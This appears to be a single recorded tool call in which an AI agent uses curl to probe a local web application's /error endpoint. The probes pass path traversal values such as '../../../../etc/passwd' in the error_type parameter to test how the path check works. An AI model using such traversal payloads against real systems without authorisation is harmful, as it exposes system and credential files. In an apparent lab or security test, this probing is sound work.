# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"读取 400 响应正文确认路径校验逻辑，并用单级 ../ 与子目录形式对照","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 echo '--- traversal 400 body ---' \u0026\u0026 curl -s -b cj.txt --get --data-urlencode 'error_type=../../../../etc/passwd' --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error' \u0026\u0026 echo \u0026\u0026 echo '--- ../ single ---' \u0026\u0026 curl -s -i -b cj.txt --get --data-urlencode 'error_type=../not_implemented.html' --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error' | head -20 \u0026\u0026 echo '--- subdir ---' \u0026\u0026 curl -s -i -b cj.txt --get --data-urlencode 'error_type=errors/not_implemented.html' --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error' | head -12","timeout":40},"identifier":"error_type_400_body"}
```

